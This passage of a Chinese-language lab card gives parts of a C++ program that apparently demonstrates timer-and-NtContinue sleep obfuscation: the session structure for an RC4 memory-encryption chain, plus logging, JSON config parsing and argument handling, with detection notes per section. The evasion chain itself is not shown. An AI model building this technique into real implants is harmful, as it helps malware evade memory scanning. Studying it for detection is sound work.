#include <windows.h>
#include <algorithm>
#include <chrono>
#include <cctype>
#include <cwctype>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <map>
#include <set>
#include <string>
#include <vector>

#ifndef CREATE_WAITABLE_TIMER_MANUAL_RESET
#define CREATE_WAITABLE_TIMER_MANUAL_RESET 0x00000001  // synchapi.h 常量兜底：手动重置通知计时器
#endif
#ifndef CREATE_WAITABLE_TIMER_HIGH_RESOLUTION
#define CREATE_WAITABLE_TIMER_HIGH_RESOLUTION 0x00000002  // synchapi.h 常量兜底：高分辨率计时器（1803+）
#endif

// D02 第 2、6 节编译期默认宏；字符串宏带引号，数字宏不带引号。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_SLEEP_MS_DEFAULT
#define CSKF_SLEEP_MS_DEFAULT 2000
#endif
#ifndef CSKF_RC4_KEY_DEFAULT
#define CSKF_RC4_KEY_DEFAULT "cskf-lab-key0001"  // 16 字节公开测试向量，非真实密钥
#endif
#ifndef CSKF_TIMER_FLAGS_DEFAULT
#define CSKF_TIMER_FLAGS_DEFAULT 2  // CREATE_WAITABLE_TIMER_HIGH_RESOLUTION
#endif

namespace {
// UString32：SystemFunction032 使用的 16 字节字符串/缓冲描述（与 UNICODE_STRING/CRYPT_BUFFER 布局一致）。
struct UString32 { DWORD Length; DWORD MaximumLength; PVOID Buffer; };
static_assert(sizeof(UString32) == 16, "x64 UString32 must be 16 bytes: DWORD, DWORD, 8-byte pointer");
// RtlOsVersionInfo：对应 ntdll!RtlGetVersion 的 RTL_OSVERSIONINFOEXW 布局，避免未声明清单导致版本号被 shim。
struct RtlOsVersionInfo {
    DWORD dwOSVersionInfoSize, dwMajorVersion, dwMinorVersion, dwBuildNumber, dwPlatformId;
    wchar_t szCSDVersion[128];
};
static_assert(sizeof(RtlOsVersionInfo) == 276, "RTL_OSVERSIONINFOEXW layout size check");

using PFN_NT_CONTINUE = LONG (NTAPI*)(PCONTEXT, BOOLEAN);       // ntdll!NtContinue：返回 NTSTATUS
using PFN_SYSFUNC032 = LONG (NTAPI*)(UString32*, UString32*);   // advapi32!SystemFunction032(Data, Key)
using PFN_RTL_CAPTURE = VOID (NTAPI*)(PCONTEXT);                // ntdll!RtlCaptureContext
using PFN_RTL_GETVERSION = LONG (NTAPI*)(RtlOsVersionInfo*);    // ntdll!RtlGetVersion
using PFN_STEP = VOID (NTAPI*)(struct LabSession*);             // 链步骤包装器统一签名：RCX=LabSession*

constexpr size_t kMaxCfgBytes = 1048576, kMaxPathChars = 260, kMaxLogMsg = 256;
constexpr size_t kKeyLen = 16, kChainStackBytes = 65536, kStepSlotBytes = 8192;
constexpr DWORD kStepCount = 7, kDefaultPayloadSize = 16384, kMaxPayloadSize = 1048576;
constexpr DWORD kHighResMinBuild = 17134;  // Windows 10 1803（2018 年 4 月更新）build 下限

// CardError：携带 D02 退出码（0–4）、错误短码与简短原因，抛出后由守卫回滚、main 统一写 fatal。
struct CardError {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};

// LabSession：所有链期必须可访问的参数与 CONTEXT 都放在本结构（静态存储，非加密页）。
// volatile/Interlocked 字段用于主线程与工作线程间共享阶段状态，普通字段在线程句柄等待同步后读取。
struct LabSession {
    DWORD sleepMs = 2000, timerFlags = 2, payloadSize = 16384;
    std::string rc4Key;
    HANDLE hTimer = nullptr, doneEvent = nullptr, hWorker = nullptr;
    HMODULE hAdvapi32 = nullptr;
    PFN_NT_CONTINUE pfnNtContinue = nullptr;
    PFN_SYSFUNC032 pfnSysFunc = nullptr;
    PFN_RTL_CAPTURE pfnRtlCapture = nullptr;
    BYTE* payload = nullptr;
    SIZE_T bytes = 0;
    DWORD baselineProtect = 0;
    BYTE keyBytes[kKeyLen] = {};
    UString32 dataU{}, keyU{};
    LARGE_INTEGER dueTime{};
    volatile LONG chainPhase = 0, failedStep = 0, protectChanged = 0, encrypted = 0;
    volatile LONG resumedSavedCtx = 0, lastNtStatus = 0, win32Err = 0, rescueCount = 0;
    DWORD oldProt1 = 0, oldProt2 = 0;
    ULONGLONG armTick = 0, wakeTick = 0, launchTick = 0;
    ULONG_PTR chainStackBase = 0, workerStackLo = 0, workerStackHi = 0;
    PVOID chainStackMem = nullptr;
    bool workerDone = false;
    int setupRc = 0;
    const char* setupShort = nullptr;
    std::string setupDetail;
    UINT64 origHash = 0;
    double origEntropy = 0.0;
    alignas(64) CONTEXT savedCtx{};
    alignas(64) CONTEXT ropCtx[kStepCount]{};
};
LabSession g_session;                 // 静态存储：位于 EXE 数据段，不在加密范围内
LabSession* g_s = &g_session;         // ChainJump 从非返回包装器侧获取会话指针
int g_logLevel = 1;                   // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
constexpr const char* kComponent = "timerntsleep";
```
条件：见卡头前提；本段另需 MSVC x64 编译器（`_WIN64` 未定义直接编译失败）与 Windows SDK 10.0.22621；`CSKF_*_DEFAULT` 宏若由命令行覆盖，字符串宏必须自带双引号、数字宏不加引号。
检测/噪声：纯编译期声明与进程内静态存储初始化，不产生文件、网络、计时器或页保护系统调用；`g_session` 位于 `MEM_IMAGE` 数据区，入链前会被列入排除区。

### 2. JSON Lines 日志、数值解析、UTF-8 校验与摘要/熵函数

本段实现日志级别解析、JSON 字符串转义、RFC 3339 UTC 毫秒时间戳、D02 固定字段日志输出 `emitLog`（可选 `err`/`bytes`/`duration_ms`），以及十进制 `parseU32`、严格 UTF-8 校验 `validUtf8`、FNV-1a 64 摘要和香农熵计算。熵值仅用于教学比较「低熵明文图样」与「RC4 加密后近均匀字节分布」，不作为独立判恶意依据。

```cpp
// timer_ntcontinue_sleep.cpp 第 2/12 段：JSON Lines 日志、数值解析、UTF-8 校验与摘要/熵函数
// levelOf：把 D02 日志级别字符串映射为 0–3；非法枚举返回 -1，由配置层归类 E_ARG。
int levelOf(const char* s) {
    if (!s) return -1;
    if (std::strcmp(s, "DEBUG") == 0) return 0;
    if (std::strcmp(s, "INFO") == 0) return 1;
    if (std::strcmp(s, "WARN") == 0) return 2;
    if (std::strcmp(s, "ERROR") == 0) return 3;
    return -1;
}

// jsonEscape：按 RFC 8259 转义双引号、反斜杠与 C0 控制字符；输入 UTF-8 多字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}

// utcNow：生成 YYYY-MM-DDTHH:MM:SS.mmmZ 格式的 UTC 毫秒时间戳；gmtime_s 失败时返回全零兜底串。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{};
    if (gmtime_s(&utc, &sec) != 0) return "1970-01-01T00:00:00.000Z";
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
        utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
        utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}

// emitLog：按 D02 第 4 节向 stderr 写一行 JSON Lines；低于 g_logLevel 直接丢弃，写失败不影响退出码。
// msg/err 各截断到 256 字符并转义；不输出 session_id/task_id 以外的会话字段，不打印密钥或绝对地址。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr,
             long long bytes = -1, long long durationMs = -1) {
    if (lvl < g_logLevel) return;  // 级别过滤：避免 DEBUG 细节在默认 INFO 下刷量
    std::string line = std::string("{\"ts\":\"") + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, kMaxLogMsg)) + "\"";
    if (err && *err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, kMaxLogMsg)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);           // 仅记录非负字节数
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}

// winErr：把 Win32 错误码格式化为十进制文本，避免 FormatMessage 的本地化差异。
std::string winErr(DWORD e) { return "Win32 error " + std::to_string(static_cast<unsigned long>(e)); }

// parseU32：只接受非空纯十进制数字且不超过 UINT32_MAX；空串、负号、空格、小数点或溢出返回 false。
bool parseU32(const std::string& s, DWORD& out) {
    if (s.empty()) return false;
    UINT64 v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<UINT64>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;  // 先查上界再累加，防大数回绕
    }
    out = static_cast<DWORD>(v);
    return true;
}

// validUtf8：按 RFC 3629 校验字节串；拒绝截断序列、非法续字节、过长编码、>U+10FFFF 与代理区码点。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直通
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;  // 非法首字节或剩余字节不足
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须为 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}

// fnv1a64：64 位 FNV-1a 非密码学摘要，仅用于核对「解密后字节与加密前完全一致」，不作完整性签名。
UINT64 fnv1a64(const BYTE* p, SIZE_T n) {
    UINT64 h = 14695981039346656037ULL;
    for (SIZE_T i = 0; i < n; ++i) { h ^= p[i]; h *= 1099511628211ULL; }
    return h;
}

// shannonEntropy：计算缓冲区香农熵（bit/byte，范围 0–8）；n=0 返回 0。内存中只存 256 个计数器。
double shannonEntropy(const BYTE* p, SIZE_T n) {
    if (!p || n == 0) return 0.0;
    SIZE_T counts[256] = {};
    for (SIZE_T i = 0; i < n; ++i) ++counts[p[i]];  // 统计各字节值频次
    double ent = 0.0, log2v = std::log(2.0);
    for (int i = 0; i < 256; ++i) {
        if (!counts[i]) continue;  // 跳过零概率桶，避免 log(0)
        double pr = static_cast<double>(counts[i]) / static_cast<double>(n);
        ent -= pr * (std::log(pr) / log2v);
    }
    return ent;
}
```
条件：见卡头前提；本段均为纯内存计算或向已打开的 `stderr` 追加一行日志，不修改载荷页保护、不创建内核对象。
检测/噪声：纯计算函数无独立系统遥测；`emitLog` 会在 `stderr` 产生可捕获的用户态写句柄行为，若重定向到文件则产生普通文件追加写，字段中不含密钥、载荷字节与绝对地址。

### 3. 最小严格 JSON 解析器（拒绝重复键、非法转义与尾随内容）

本段实现 `MiniJson`：对配置文本做单遍递归下降校验，拒绝重复键（含嵌套对象）、原始控制字符、孤立代理项、`NaN/Infinity`、前导零与尾随垃圾，嵌套深度限制在 32 层；顶层对象的已知字段提取到 `fields`（`kind=1` 字符串、`kind=2` 数字、`kind=3` 其他值），嵌套对象/数组只验证语法不存入映射。

```cpp
// timer_ntcontinue_sleep.cpp 第 3/12 段：最小严格 JSON 解析器
struct JsonField { int kind = 0; std::string val; };  // kind: 1=字符串, 2=数字文本, 3=字面量/数组/对象

// MiniJson：只持有外部字符串引用；fields 保存顶层键值供 mergeField 做类型检查与四层合并。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    std::map<std::string, JsonField> fields;
    explicit MiniJson(const std::string& t) : s(t) {}  // 调用方须保证 t 在本对象生命周期内存活

    // ws：跳过 RFC 8259 允许的四种空白字符（空格、制表、换行、回车）。
    void ws() { while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\n' || s[p] == '\r')) ++p; }

    // lit：精确匹配 true/false/null 字面量；成功前移游标，失败返回 false 且不修改业务字段。
    bool lit(const char* w) { size_t n = std::strlen(w); if (s.compare(p, n, w) != 0) return false; p += n; return true; }

    // hex4：读取 4 位十六进制字符组成码元；位数不足或含非十六进制字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            int d = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                    (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }

    // appendUtf8：把合法码点编码为 1–4 字节 UTF-8 追加到 out；调用方已保证码点非代理区且 ≤U+10FFFF。
    static void appendUtf8(std::string& o, unsigned int cp) {
        if (cp <= 0x7F) { o += static_cast<char>(cp); return; }
        if (cp <= 0x7FF) {
            o += static_cast<char>(0xC0 | (cp >> 6));
            o += static_cast<char>(0x80 | (cp & 0x3F)); return;
        }
        if (cp <= 0xFFFF) {
            o += static_cast<char>(0xE0 | (cp >> 12));
            o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
            o += static_cast<char>(0x80 | (cp & 0x3F)); return;
        }
        o += static_cast<char>(0xF0 | (cp >> 18));
        o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F));
        o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        o += static_cast<char>(0x80 | (cp & 0x3F));
    }

    // str：解析带双引号的 JSON 字符串到 out；遇未转义控制字符、未知转义、未闭合或孤立代理项返回 false。
    bool str(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;  // 闭合引号，结束本字符串
            if (c < 0x20) return false;  // 原始控制字符必须走反斜杠转义
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b';
            else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n';
            else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                unsigned int cp = 0;
                if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理后必须紧跟 \uDC00–\uDFFF 低代理
                    if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                    p += 2;
                    unsigned int lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                appendUtf8(out, cp);
            } else return false;  // 非 RFC 8259 转义字符（如 \x、\0）拒绝
        }
        return false;  // 文件结束仍未闭合字符串
    }

    // number：按 RFC 8259 校验整数/小数/指数词法并返回原文；不转浮点，避免精度丢失掩盖类型问题。
    bool number(std::string& out) {
        size_t beg = p;
        if (p < s.size() && s[p] == '-') ++p;
        if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
        if (s[p] == '0') ++p;  // 前导零后不得直接再接数字，后续分隔符检查会拦截 01 这类输入
        else while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        if (p < s.size() && s[p] == '.') {
            ++p;
            if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
            while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p;
            if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
            while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        }
        out = s.substr(beg, p - beg);
        return true;
    }

    // value：解析任意合法 JSON 值并记录 kind；容器类值只递归校验语法，不展开到顶层 fields。
    bool value(JsonField& out, int depth) {
        if (depth > 32) return false;  // 限制嵌套深度，防深数组/对象耗尽栈
        ws();
        if (p >= s.size()) return false;
        char c = s[p];
        if (c == '{') { out.kind = 3; return object(nullptr, depth); }
        if (c == '[') {
            ++p; ws(); out.kind = 3;
            if (p < s.size() && s[p] == ']') { ++p; return true; }
            for (;;) {
                JsonField item;
                if (!value(item, depth + 1)) return false;
                ws();
                if (p >= s.size()) return false;
                if (s[p] == ',') { ++p; continue; }
                if (s[p] == ']') { ++p; return true; }
                return false;  // 数组元素间既非逗号也非右括号
            }
        }
        if (c == '"') { out.kind = 1; return str(out.val); }
        if (c == 't') { out.kind = 3; return lit("true"); }
        if (c == 'f') { out.kind = 3; return lit("false"); }
        if (c == 'n') { out.kind = 3; return lit("null"); }
        out.kind = 2; return number(out.val);
    }

    // object：解析 JSON 对象并检测同级重复键；outMap 非空时把键值写入 outMap（仅顶层调用传入）。
    bool object(std::map<std::string, JsonField>* outMap, int depth) {
        ws();
        if (p >= s.size() || s[p++] != '{') return false;
        std::set<std::string> keys;
        ws();
        if (p < s.size() && s[p] == '}') { ++p; return true; }  // 空对象 {} 合法，字段由下层默认值补齐
        for (;;) {
            ws();
            std::string key;
            if (!str(key) || keys.count(key)) return false;  // 重复键直接判 E_JSON
            keys.insert(key);
            ws();
            if (p >= s.size() || s[p++] != ':') return false;
            JsonField child;
            if (!value(child, depth + 1)) return false;
            if (outMap) (*outMap)[key] = child;
            ws();
            if (p >= s.size()) return false;
            if (s[p] == ',') { ++p; continue; }
            if (s[p] == '}') { ++p; return true; }
            return false;
        }
    }

    // parse：要求顶层为 JSON 对象且完整消费全部字节；BOM/非 UTF-8/空文本由外层先过滤。
    bool parse() { ws(); if (!object(&fields, 0)) return false; ws(); return p == s.size(); }
};
```
条件：见卡头前提；调用前输入文本已通过 ≤1 MiB、无 BOM 与 `validUtf8` 校验，并在 `MiniJson` 存活期间保持内容不变；类内成员函数实现在同一结构体中声明顺序满足 MSVC 类内完整查找（后定义的 `object` 可被先定义的 `value` 调用）。
检测/噪声：纯内存解析，不读写文件、不调用任何 Win32 内存/定时器接口，无独立系统事件；解析失败由调用方归类为退出 3（`E_JSON`）或类型错误 `E_VERIFY`。

### 4. 配置文件读取、命令行解析与四层占位符合并

本段按 D02 第 3.2 与第 6 节实现 `<CONFIG_FILE>` 解析（`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`）、≤1 MiB 的 UTF-8 JSON 读取，以及 `<SLEEP_MS>`、`<RC4_KEY>`、`<TIMER_FLAGS>`、`<LOG_LEVEL>` 的四层合并（命令行 > `CSKF_*` 环境变量 > JSON > 编译期默认宏）。显式配置文件缺失、权限拒绝、JSON 语法/编码错误与字段类型错误分别映射到 D02 对应的退出码与短码。

```cpp
// timer_ntcontinue_sleep.cpp 第 4/12 段：配置文件读取、命令行解析与四层占位符合并
// toWide：把命令行/环境变量中的 ANSI（系统代码页）路径转为 UTF-16；空串或转换失败返回空串。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return {};  // 空路径不允许进入 CreateFileW
    int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));  // 去掉结尾 NUL
    return w;
}

// readConfigFile：读取 ≤1 MiB 配置文件；默认路径缺失返回空串且 loaded=false，显式路径缺失抛 E_ARG(1)。
// 权限拒绝归 E_PERM(4)，其它打开/读取错误归 E_INTERNAL(2)，超 1 MiB 归 E_JSON(3)；句柄在离开作用域前必关。
std::string readConfigFile(const std::string& path, bool explicitCfg, bool& loaded) {
    loaded = false;
    std::wstring wp = toWide(path);
    if (wp.empty() || wp.size() > kMaxPathChars) throw CardError(1, "E_ARG", "config path empty or >260 chars");
    HANDLE h = CreateFileW(wp.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config file not found");
            return {};  // 默认 ./cskf.json 不存在：跳过 JSON 层
        }
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config open denied: " + winErr(e));
        throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    }
    struct FileGuard { HANDLE h; ~FileGuard() { CloseHandle(h); } } guard{h};  // RAII 保证异常分支也关句柄
    std::string text;
    char buf[65536];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                "config read failed: " + winErr(e));
        }
        if (got == 0) break;  // 已到文件末尾
        if (text.size() + got > kMaxCfgBytes) throw CardError(3, "E_JSON", "config exceeds 1 MiB");
        text.append(buf, got);
    }
    loaded = true;
    return text;
}

struct Options {
    std::map<std::string, std::string> kv;  // 命令行给出的字段覆盖值（键用 JSON 字段名）
    bool explicitConfig = false, selftest = false;
};

struct Config {
    std::string configPath, logLevel, rc4Key;
    DWORD sleepMs = 2000, timerFlags = 2, payloadSize = kDefaultPayloadSize;
    bool jsonLoaded = false;
};

// usage：向 stdout 打印本卡命令行与占位符参数说明，不读取配置文件。
void usage() {
    std::printf("CreateWaitableTimerEx + SetWaitableTimer + NtContinue sleep lab (R-C2X-218, own process only)\n"
        "  --config <file>      JSON config (D02 priority: CLI > CSKF_* env > JSON > macro)\n"
        "  --sleep-ms <N>       SLEEP_MS: 50..300000 ms (default 2000)\n"
        "  --rc4-key <16chars>  RC4_KEY: exactly 16 printable ASCII chars (prefer CSKF_RC4_KEY env)\n"
        "  --timer-flags <0..3> TIMER_FLAGS: 0=plain sync, 1=manual-reset, 2=high-res sync, 3=high-res manual\n"
        "  --log-level <L>      DEBUG|INFO|WARN|ERROR\n"
        "  --payload-size <N>   demo buffer bytes: 4096..1048576, multiple of 4096 (default 16384)\n"
        "  --selftest           read-only precheck; no VirtualAlloc/VirtualProtect/timer/thread/NtContinue\n"
        "  --help               print usage and exit 0\n");
}

// parseArgs：解析命令行到 Options；未知参数、缺值或空值抛 E_ARG(1)；--help 打印后直接以 0 退出。
Options parseArgs(int argc, char** argv) {
    Options o;
    const std::map<std::string, std::string> flags = {
        {"--config", "config_file"}, {"--log-level", "log_level"}, {"--sleep-ms", "sleep_ms"},
        {"--rc4-key", "rc4_key"}, {"--timer-flags", "timer_flags"}, {"--payload-size", "payload_size"}
    };
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        if (a == "--help") { usage(); std::exit(0); }
        if (a == "--selftest") { o.selftest = true; continue; }
        auto it = flags.find(a);
        if (it == flags.end()) throw CardError(1, "E_ARG", "unknown argument: " + a);
        if (i + 1 >= argc || !argv[i + 1][0]) throw CardError(1, "E_ARG", a + " requires a non-empty value");
        o.kv[it->second] = argv[++i];  // 消费紧随其后的参数值
        if (it->second == "config_file") o.explicitConfig = true;
    }
    return o;
}

// mergeField：按 CLI > 环境变量 > JSON 字段 > 默认宏合并单个字段；numeric=true 要求 JSON 为非负整数。
// JSON 字段类型不符或小数/负数抛 E_VERIFY(3)，其余格式与范围问题留给调用方按 E_ARG(1) 统一校验。
std::string mergeField(const Options& o, const MiniJson& j, const char* field,
                       const char* envName, const std::string& def, bool numeric) {
    auto it = o.kv.find(field);
    if (it != o.kv.end()) return it->second;  // 第 1 层：命令行显式参数优先
    const char* env = std::getenv(envName);
    if (env && *env) return env;              // 第 2 层：非空 CSKF_* 环境变量
    auto jf = j.fields.find(field);
    if (jf != j.fields.end()) {               // 第 3 层：JSON 字段（严格核对类型）
        if (numeric) {
            if (jf->second.kind != 2 || jf->second.val.find_first_not_of("0123456789") != std::string::npos)
                throw CardError(3, "E_VERIFY", std::string(field) + " must be a non-negative integer");
        } else if (jf->second.kind != 1) {
            throw CardError(3, "E_VERIFY", std::string(field) + " must be a JSON string");
        }
        return jf->second.val;
    }
    return def;                               // 第 4 层：编译期默认宏
}

// loadConfig：完成文件读取、JSON 校验、四层合并与范围校验，输出 Config 并设置日志级别阈值。
// 失败分类：显式缺失 E_ARG(1)、权限 E_PERM(4)、JSON 非法 E_JSON(3)、类型不符 E_VERIFY(3)、数值/枚举越界 E_ARG(1)。
Config loadConfig(const Options& o) {
    Config c;
    std::string cfgPath;
    bool explicitPath = o.explicitConfig;
    if (o.kv.count("config_file")) cfgPath = o.kv.at("config_file");
    else {
        const char* envCfg = std::getenv("CSKF_CONFIG");
        if (envCfg && *envCfg) { cfgPath = envCfg; explicitPath = true; }
        else cfgPath = CSKF_CONFIG_DEFAULT;  // 默认路径允许缺失并跳过文件层
    }
    std::string text = readConfigFile(cfgPath, explicitPath, c.jsonLoaded);
    MiniJson mj(text);  // text 在本函数内一直存活
    if (c.jsonLoaded) {
        if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
            static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
            throw CardError(3, "E_JSON", "config contains UTF-8 BOM");
        if (!validUtf8(text)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        if (!mj.parse()) throw CardError(3, "E_JSON", "config JSON syntax invalid or top-level not object");
    }
    c.configPath = cfgPath;
    c.logLevel = mergeField(o, mj, "log_level", "CSKF_LOG_LEVEL", CSKF_LOG_LEVEL_DEFAULT, false);
    std::string sSleep = mergeField(o, mj, "sleep_ms", "CSKF_SLEEP_MS", std::to_string(CSKF_SLEEP_MS_DEFAULT), true);
    std::string sFlags = mergeField(o, mj, "timer_flags", "CSKF_TIMER_FLAGS", std::to_string(CSKF_TIMER_FLAGS_DEFAULT), true);
    c.rc4Key = mergeField(o, mj, "rc4_key", "CSKF_RC4_KEY", CSKF_RC4_KEY_DEFAULT, false);
    std::string sPayload = o.kv.count("payload_size") ? o.kv.at("payload_size") : std::to_string(kDefaultPayloadSize);

    int lvl = levelOf(c.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (!parseU32(sSleep, c.sleepMs) || c.sleepMs < 50 || c.sleepMs > 300000)
        throw CardError(1, "E_ARG", "sleep_ms out of range (50..300000)");
    if (!parseU32(sFlags, c.timerFlags) || c.timerFlags > 3)
        throw CardError(1, "E_ARG", "timer_flags out of allowed bitmask 0..3");
    if (!parseU32(sPayload, c.payloadSize) || c.payloadSize < 4096 ||
        c.payloadSize > kMaxPayloadSize || (c.payloadSize % 4096 != 0))
        throw CardError(1, "E_ARG", "payload_size must be 4096..1048576 and page aligned");
    if (c.rc4Key.size() != kKeyLen) throw CardError(1, "E_ARG", "rc4_key must be exactly 16 bytes");
    for (unsigned char ch : c.rc4Key)  // 限定可打印 ASCII，避免控制字符或 NUL 破坏描述结构语义
        if (ch < 0x21 || ch > 0x7E) throw CardError(1, "E_ARG", "rc4_key bytes must be printable ASCII 0x21..0x7E");

    g_logLevel = lvl;  // 校验全部通过后再切换日志过滤阈值
    const std::set<std::string> known = {"log_level", "sleep_ms", "rc4_key", "timer_flags"};
    for (const auto& kv : mj.fields)  // 未知字段只记字段名，不输出字段值（防误粘贴敏感内容泄露）
        if (!known.count(kv.first)) emitLog(2, "WARN", "config.unknown", 0, "unknown config field ignored: " + kv.first);
    if (!c.jsonLoaded) emitLog(2, "WARN", "config.default_missing", 0, "default config not present; defaults used");
    emitLog(1, "INFO", "config.loaded", 0, "config loaded: log_level=" + c.logLevel +
        " sleep_ms=" + std::to_string(c.sleepMs) + " timer_flags=" + std::to_string(c.timerFlags) +
        " key_len=" + std::to_string(c.rc4Key.size()) + " payload_size=" + std::to_string(c.payloadSize) +
        " json_loaded=" + (c.jsonLoaded ? "true" : "false"));
    return c;
}
```
条件：见卡头前提；配置文件路径来自命令行、环境变量或默认相对路径，长度不超过 260 字符；只读取文件内容，不创建或改写配置，密钥环境变量只在本进程内读取。
检测/噪声：读取 `cskf.json` 是一次普通文件读（受主机文件审核策略约束）；`config.unknown` 只记键名，`config.loaded` 只记密钥长度 `16`，不记 `<RC4_KEY>` 内容；显式配置缺失在写任何内存或创建计时器前退出 1。

### 5. OS 构建版本、CET 影子栈、模块归属与导出解析

